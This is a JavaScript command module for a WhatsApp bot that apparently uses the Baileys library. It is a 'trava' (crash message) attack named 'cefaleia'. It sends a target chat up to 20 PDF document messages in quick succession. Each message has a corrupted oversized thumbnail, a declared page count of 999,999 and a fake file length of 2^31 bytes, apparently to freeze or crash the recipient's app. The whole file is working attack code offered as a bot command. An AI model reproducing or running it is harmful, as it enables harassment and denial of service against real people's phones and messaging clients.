import { PREFIX } from "../../../config.js";
import { executarTrava, novoId, numero, thumbPodre, THUMB, sleep } from "../../../utils/travaLib.js";

const mod = {
  slug: "cefaleia",
  nome: "cefaleia",
  async run(sock, jid, opts = {}) {
    const { prepareWAMessageMedia } = await import("baileys");
    const lado = numero(opts, "lado", 16384);
    const paginas = numero(opts, "paginas", 999999);
    const rep = Math.min(numero(opts, "rep", 5), 20);

    const up = await prepareWAMessageMedia(
      { document: THUMB, mimetype: "application/pdf", fileName: "cefaleia.pdf" },
      { upload: sock.waUploadToServer }
    );

    for (let i = 0; i < rep; i++) {
      await sock.relayMessage(
        jid,
        {
          documentMessage: {
            ...up.documentMessage,
            mimetype: "application/pdf",
            fileName: `cefaleia-${i}.pdf`,
            pageCount: paginas,
            fileLength: 2 ** 31,
            jpegThumbnail: thumbPodre(lado),
            caption: "🦠 cefaleia " + i,
          },
        },
        { messageId: novoId() }
      );
      if (i < rep - 1) await sleep(300);
    }
  },
};

export default {
  name: "cefaleia",
  description: "PDFs com thumbnail corrompido e 999 mil páginas, em série.",
  commands: ["cefaleia", "trava-cefaleia"],
  usage: `${PREFIX}trava cefaleia --rep 5`,
  handle: (ctx) => executarTrava(ctx, mod),
};